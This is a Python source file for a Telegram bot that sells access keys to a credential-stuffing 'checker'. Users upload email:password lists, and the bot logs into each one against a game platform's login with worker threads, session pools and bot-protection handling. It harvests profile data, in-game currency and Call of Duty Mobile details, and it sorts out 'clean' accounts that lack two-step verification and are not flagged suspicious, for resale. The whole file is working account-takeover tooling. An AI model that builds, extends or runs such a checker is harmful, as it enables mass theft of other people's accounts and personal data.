import asyncio, json, logging, threading, time, uuid
from datetime import datetime
from pathlib import Path
from typing import Dict, List, Optional, Tuple
from concurrent.futures import ThreadPoolExecutor, as_completed

from telegram import Update, InputFile
from telegram.ext import ContextTypes
from telegram.constants import ParseMode

from config import (
    ADMIN_IDS, ACCESS_KEY_FILE, USED_KEY_FILE, RESULTS_DIR,
    KEY_TTL_SECONDS, MAX_ACCOUNTS_PER_KEY, MAX_FILE_SIZE_MB, MAX_THREADS, update_profile
)

try:
    from checker_core import (
        _make_session, clean_account_line, format_codm_region,
        format_mobile_number, prelogin, login, get_codm_access_token,
        DataDomeManager, CookieManager, ProxyManager,
    )
except ImportError:
    _make_session = None
    def clean_account_line(l):
        if ":" in l: return tuple(l.strip().split(":",1))
        return (None, None)
    def format_codm_region(r): return r
    def format_mobile_number(m, c): return m
    prelogin = login = get_codm_access_token = DataDomeManager = CookieManager = ProxyManager = None

try:
    from checker_core import get_user_profile, get_codm_account_info
except ImportError:
    def get_user_profile(s): return None
    def get_codm_account_info(a, o, u): return None

logger = logging.getLogger(__name__)

class KeyStore:
    def __init__(self):
        self.lock = threading.Lock(); self.keys = {}; self.used = {}; self._load()
    def _load(self):
        if ACCESS_KEY_FILE.exists():
            try: self.keys = json.loads(ACCESS_KEY_FILE.read_text())
            except Exception: self.keys = {}
        if USED_KEY_FILE.exists():
            try: self.used = json.loads(USED_KEY_FILE.read_text())
            except Exception: self.used = {}
    def _save(self):
        ACCESS_KEY_FILE.write_text(json.dumps(self.keys, indent=2))
        USED_KEY_FILE.write_text(json.dumps(self.used, indent=2))
    def generate(self, max_accounts=None, ttl=None, created_by=0):
        key = f"XCH-{uuid.uuid4().hex[:16].upper()}"
        with self.lock:
            self.keys[key] = {"created_at": time.time(), "created_by": created_by,
                "max_accounts": max_accounts or MAX_ACCOUNTS_PER_KEY, "ttl": ttl or KEY_TTL_SECONDS,
                "used": False, "used_by": None, "used_at": None}
            self._save()
        return key
    def redeem(self, key, user_id):
        key = key.strip().upper()
        with self.lock:
            if key in self.used:
                info = self.used[key]
                if info["user_id"] == user_id:
                    if time.time() > info["expires_at"]: return False, "❌ Your key has expired."
                    return True, f"✅ Key already active. Valid ~{int((info['expires_at']-time.time())//3600)}h."
                return False, "❌ Key already used by another user."
            if key not in self.keys: return False, "❌ Invalid key."
            info = self.keys[key]
            if info["used"]: return False, "❌ Key already used."
            self.used[key] = {"user_id": user_id, "used_at": time.time(), "expires_at": time.time()+info["ttl"],
                              "max_accounts": info["max_accounts"], "accounts_checked": 0}
            info["used"] = True; info["used_by"] = user_id; info["used_at"] = time.time(); self._save()
        return True, f"✅ Key activated! Valid {info['ttl']//3600}h, max {info['max_accounts']} accounts."
    def validate(self, user_id):
        with self.lock:
            for key, info in self.used.items():
                if info["user_id"] == user_id:
                    if time.time() > info["expires_at"]: return False, None, "❌ Your key has expired."
                    return True, info, ""
            return False, None, "❌ No active checker key. Use /redeem <XCH-KEY>"
    def get_key_info(self, user_id):
        with self.lock:
            for key, info in self.used.items():
                if info["user_id"] == user_id: return {"key": key, **info}
        return None
    def increment_usage(self, user_id, count=1):
        with self.lock:
            for key, info in self.used.items():
                if info["user_id"] == user_id:
                    info["accounts_checked"] += count; self._save()
                    return info["accounts_checked"] <= info["max_accounts"]
            return False
    def revoke(self, key):
        key = key.strip().upper()
        with self.lock: self.used.pop(key, None); self.keys.pop(key, None); self._save()
        return True

keystore = KeyStore()

class UserState:
    def __init__(self):
        self.accounts: List[Tuple[str,str]] = []
        self.running = False; self.cancel_event = threading.Event()
        self.stats = {k:0 for k in ("total","done","valid","invalid","clean","not_clean","has_codm","no_codm","error","highest_clean","highest_shell")}
        self.clean_lines = []; self.results_file = None; self.progress_msg_id = None; self.chat_id = None

user_states: Dict[int, UserState] = {}
state_lock = threading.Lock()
def get_checker_state(uid):
    with state_lock:
        if uid not in user_states: user_states[uid] = UserState()
        return user_states[uid]

def check_account_worker(account, password, datadome_mgr, cookie_mgr, proxy_mgr, session=None):
    res = {"account":account,"password":password,"is_error":True,"error_reason":"Unknown","is_clean":False,
           "has_codm":False,"codm_level":0,"shell_balance":0,"uid":"N/A","username":"N/A","codm_region":"N/A",
           "codm_nickname":"N/A","country":"N/A","formatted_mobile":"N/A","nickname":"N/A","email_display":"N/A",
           "signature":"N/A","avatar":"N/A","two_step_verify":"N/A","suspicious":"N/A","open_id":"N/A","codm_uid":"N/A"}
    own = session is None
    if own and _make_session: session = _make_session()
    try:
        if not _make_session: res["error_reason"] = "checker_core missing"; return res
        v1, v2, _ = prelogin(session, account, datadome_mgr, cookie_mgr, proxy_manager=proxy_mgr)
        if v1 in ('NO_ACCOUNT','ERROR_AUTH','IP_BLOCKED','NETWORK_ERROR'): res["error_reason"]=v1; return res
        if not v1 or not v2: res["error_reason"]="Prelogin failed"; return res
        sso = login(session, account, password, v1, v2)
        if not sso: res["error_reason"]="Invalid credentials"; return res
        if isinstance(sso, str) and sso.startswith("permanent_fail:"): res["error_reason"]=sso.split(":",1)[1]; return res
        res["is_error"] = False
        try:
            p = get_user_profile(session)
            if p and isinstance(p, dict):
                res["uid"]=p.get("uid","N/A"); res["username"]=p.get("username","N/A")
                res["shell_balance"]=int(p.get("shell_balance",0) or 0); res["country"]=p.get("country","N/A")
                res["formatted_mobile"]=format_mobile_number(p.get("mobile_no"),p.get("country_code"))
                res["email_display"]=p.get("email_display","N/A"); res["nickname"]=p.get("nickname","N/A")
                res["signature"]=p.get("signature","N/A"); res["avatar"]=p.get("avatar","N/A")
                res["two_step_verify"]=p.get("two_step_verify","N/A"); res["suspicious"]=p.get("suspicious","N/A")
        except Exception: pass
        try:
            at, oid, uidc = get_codm_access_token(session, account, password)
            if at:
                inf = get_codm_account_info(at, oid, uidc)
                if inf and isinstance(inf, dict):
                    res["has_codm"]=True; res["codm_level"]=int(inf.get("level",0) or 0)
                    res["codm_region"]=inf.get("region","N/A"); res["codm_nickname"]=inf.get("nickname","N/A")
                    res["open_id"]=oid or "N/A"; res["codm_uid"]=uidc or "N/A"
        except Exception: pass
        res["is_clean"] = (res["has_codm"] and res["codm_level"]>0 and
                           str(res.get("suspicious","false")).lower()!="true" and
                           str(res.get("two_step_verify","")).lower()!="true")
        return res
    except Exception as e:
        res["error_reason"] = f"Exception: {e}"; return res
    finally:
        if own and session:
            try: session.close()
            except Exception: pass

def _append_result(path, res):
    lines = ["="*60, f"Account: {res['account']}:{res['password']}"]
    if res["is_error"]: lines.append(f"Error: {res['error_reason']}")
    else:
        lines += [f"UID: {res['uid']}", f"Username: {res['username']}", f"Shell: {res['shell_balance']}",
                  f"Country: {res['country']}", f"Mobile: {res['formatted_mobile']}", f"Nickname: {res['nickname']}",
                  f"Clean: {res['is_clean']}", f"Has CODM: {res['has_codm']}"]
        if res["has_codm"]:
            lines += [f"CODM Level: {res['codm_level']}", f"CODM Region: {format_codm_region(res['codm_region'])}", f"CODM Nickname: {res['codm_nickname']}"]
    lines.append("="*60)
    with open(path, "a", encoding="utf-8") as f: f.write("\n".join(lines)+"\n\n")

def _process_result(st, res):
    st.stats["done"] += 1
    if res["is_error"]: st.stats["error"]+=1; st.stats["invalid"]+=1
    else:
        st.stats["valid"]+=1
        if res["is_clean"]: st.stats["clean"]+=1; st.clean_lines.append(f"{res['account']}:{res['password']}")
        else: st.stats["not_clean"]+=1
        if res["has_codm"]: st.stats["has_codm"]+=1
        else: st.stats["no_codm"]+=1
        if res["codm_level"] > st.stats["highest_clean"] and res["is_clean"]: st.stats["highest_clean"]=res["codm_level"]
        if res["shell_balance"] > st.stats["highest_shell"]: st.stats["highest_shell"]=res["shell_balance"]
    try: _append_result(st.results_file, res)
    except Exception: pass

def _edit_progress(bot, st, final=False):
    s = st.stats; pct = (s["done"]/s["total"]*100) if s["total"] else 0
    fill = int(pct/100*20); bar = "█"*fill + "░"*(20-fill)
    text = (f"<b>{'✅ Done' if final else '⏳ Checking'}</b>\n<code>{bar}</code> {pct:.1f}%\n📊 {s['done']}/{s['total']}\n"
            f"✅ Valid: <b>{s['valid']}</b>\n❌ Invalid: <b>{s['invalid']}</b>\n✦ Clean: <b>{s['clean']}</b>\n"
            f"◈ Not Clean: <b>{s['not_clean']}</b>\n▣ Has CODM: <b>{s['has_codm']}</b>\n⚡ Errors: <b>{s['error']}</b>\n"
            f"▲ Top Clean Lv: <b>{s['highest_clean']}</b>\n◆ Top Shell: <b>{s['highest_shell']}</b>")
    try: asyncio.run_coroutine_threadsafe(bot.edit_message_text(chat_id=st.chat_id, message_id=st.progress_msg_id, text=text, parse_mode=ParseMode.HTML), bot.loop)
    except Exception: pass

async def _send_results(bot, st):
    if not st.results_file or not st.results_file.exists(): return
    try:
        with open(st.results_file,"rb") as f: await bot.send_document(chat_id=st.chat_id, document=InputFile(f, filename=st.results_file.name), caption="📄 Full results")
    except Exception: pass
    if st.clean_lines:
        try:
            cf = st.results_file.with_name(st.results_file.stem+"_clean.txt")
            cf.write_text("\n".join(st.clean_lines))
            with open(cf,"rb") as f: await bot.send_document(chat_id=st.chat_id, document=InputFile(f, filename=cf.name), caption=f"✦ Clean accounts ({len(st.clean_lines)})")
        except Exception: pass

def _run_batch(uid, bot):
    st = get_checker_state(uid)
    dm, cm, pm = DataDomeManager(), CookieManager(), ProxyManager(enabled=False)
    pool = []
    for _ in range(max(MAX_THREADS*2,4)):
        try: pool.append(_make_session())
        except Exception: pass
    plock = threading.Lock()
    def worker(a,p):
        if st.cancel_event.is_set(): return None
        sess = None
        with plock:
            if pool: sess = pool.pop()
        try: return check_account_worker(a,p,dm,cm,pm,session=sess)
        finally:
            if sess:
                with plock: pool.append(sess)
    try:
        with ThreadPoolExecutor(max_workers=MAX_THREADS) as ex:
            futs = {ex.submit(worker,a,p):a for a,p in st.accounts}
            last = 0.0
            for fut in as_completed(futs):
                if st.cancel_event.is_set(): break
                try: res = fut.result()
                except Exception as e:
                    res = {"account":futs[fut],"password":"?","is_error":True,"error_reason":str(e),"is_clean":False,
                           "has_codm":False,"codm_level":0,"shell_balance":0,"uid":"N/A","username":"N/A","codm_region":"N/A",
                           "codm_nickname":"N/A","country":"N/A","formatted_mobile":"N/A","nickname":"N/A","email_display":"N/A",
                           "signature":"N/A","avatar":"N/A","two_step_verify":"N/A","suspicious":"N/A","open_id":"N/A","codm_uid":"N/A"}
                if res is None: continue
                _process_result(st,res)
                if time.time()-last > 1.5: last=time.time(); _edit_progress(bot,st)
    finally:
        st.running=False; _edit_progress(bot,st,True)
        try: asyncio.run_coroutine_threadsafe(_send_results(bot,st), bot.loop)
        except Exception: pass
        for s in pool:
            try: s.close()
            except Exception: pass

async def _start_batch(update, ctx, st, added):
    uid = update.effective_user.id
    if st.running: await update.message.reply_text("⚠️ Already running."); return
    st.stats = {k:0 for k in st.stats}; st.stats["total"]=added; st.clean_lines=[]; st.running=True; st.cancel_event.clear()
    st.chat_id = update.effective_chat.id
    st.results_file = RESULTS_DIR / f"results_{uid}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
    st.results_file.write_text("")
    keystore.increment_usage(uid, added)
    msg = await update.message.reply_text(f"⏳ Checking <b>{added}</b> accounts…", parse_mode=ParseMode.HTML)
    st.progress_msg_id = msg.message_id
    asyncio.get_event_loop().run_in_executor(None, _run_batch, uid, ctx.bot)

async def cmd_mykey(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    info = keystore.get_key_info(update.effective_user.id)
    if not info: await update.message.reply_text("❌ No active checker key."); return
    rem = max(0, info["expires_at"]-time.time())
    await update.message.reply_text(f"🔑 <b>Checker Key</b>\n\nKey: <code>{info['key']}</code>\n⏳ Expires: <b>{int(rem//3600)}h {int((rem%3600)//60)}m</b>\n📊 Usage: <b>{info['accounts_checked']}/{info['max_accounts']}</b>", parse_mode=ParseMode.HTML)

async def cmd_checker_stats(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    s = get_checker_state(update.effective_user.id).stats
    await update.message.reply_text(f"📊 <b>Checker Stats</b>\nTotal: {s['total']} | Done: {s['done']}\n✅ Valid: {s['valid']} | ❌ Invalid: {s['invalid']}\n✦ Clean: {s['clean']} | ◈ Not Clean: {s['not_clean']}\n▣ Has CODM: {s['has_codm']} | ⚡ Errors: {s['error']}\n▲ Top Clean Lv: {s['highest_clean']} | ◆ Top Shell: {s['highest_shell']}", parse_mode=ParseMode.HTML)

async def cmd_cancel_checker(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    st = get_checker_state(update.effective_user.id)
    if not st.running: await update.message.reply_text("No checker job running."); return
    st.cancel_event.set(); await update.message.reply_text("🛑 Cancelling checker job…")

async def cmd_genkey(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id not in ADMIN_IDS: await update.message.reply_text("⛔ Admin only."); return
    max_acc = int(ctx.args[0]) if len(ctx.args)>=1 and ctx.args[0].isdigit() else MAX_ACCOUNTS_PER_KEY
    ttl = int(ctx.args[1]) if len(ctx.args)>=2 and ctx.args[1].isdigit() else KEY_TTL_SECONDS
    key = keystore.generate(max_accounts=max_acc, ttl=ttl, created_by=update.effective_user.id)
    await update.message.reply_text(f"🔑 <b>New Checker Key</b>\n\n<code>{key}</code>\nMax accounts: {max_acc}\nTTL: {ttl//3600}h", parse_mode=ParseMode.HTML)

async def cmd_revoke(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id not in ADMIN_IDS: return
    if not ctx.args: await update.message.reply_text("Usage: /revoke KEY"); return
    keystore.revoke(ctx.args[0]); await update.message.reply_text("✅ Checker key revoked.")

async def cmd_keys(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id not in ADMIN_IDS: return
    if not keystore.keys: await update.message.reply_text("No checker keys."); return
    lines = ["<b>🔑 Checker Keys</b>\n"]
    for k, v in keystore.keys.items(): lines.append(f"<code>{k}</code> — {'USED' if v['used'] else 'FREE'} — max {v['max_accounts']}")
    await update.message.reply_text("\n".join(lines), parse_mode=ParseMode.HTML)

async def handle_checker_document(update: Update, ctx: ContextTypes.DEFAULT_TYPE, doc):
    uid = update.effective_user.id; st = get_checker_state(uid)
    ok, info, msg = keystore.validate(uid)
    if not ok: await update.message.reply_text(msg, parse_mode=ParseMode.HTML); return
    if st.running: await update.message.reply_text("⚠️ Checker running. Use /cancel_checker first."); return
    fname = (doc.file_name or "").lower()
    if not (fname.endswith(".txt") or fname.endswith(".csv")):
        await update.message.reply_text("⚠️ Send <b>.txt</b> or <b>.csv</b> (<code>email:password</code>)", parse_mode=ParseMode.HTML); return
    if doc.file_size and doc.file_size > MAX_FILE_SIZE_MB*1024*1024:
        await update.message.reply_text(f"⚠️ Max {MAX_FILE_SIZE_MB}MB for checker."); return
    try:
        tg_file = await ctx.bot.get_file(doc.file_id)
        raw = await tg_file.download_as_bytearray()
        text = bytes(raw).decode("utf-8", errors="ignore")
    except Exception as e: await update.message.reply_text(f"❌ Download failed: {e}"); return
    accounts = []; seen = set()
    for line in text.splitlines():
        acc, pwd = clean_account_line(line)
        if acc and pwd and (acc,pwd) not in seen: accounts.append((acc,pwd)); seen.add((acc,pwd))
    if not accounts: await update.message.reply_text("⚠️ No valid <code>email:password</code> lines."); return
    rem = info["max_accounts"] - info["accounts_checked"]
    if len(accounts) > rem: await update.message.reply_text(f"⚠️ Key allows {rem} more, file has {len(accounts)}."); return
    st.accounts = accounts
    await update.message.reply_text(f"📥 Loaded <b>{len(accounts)}</b> accounts from <code>{fname}</code>", parse_mode=ParseMode.HTML)
    await _start_batch(update, ctx, st, len(accounts))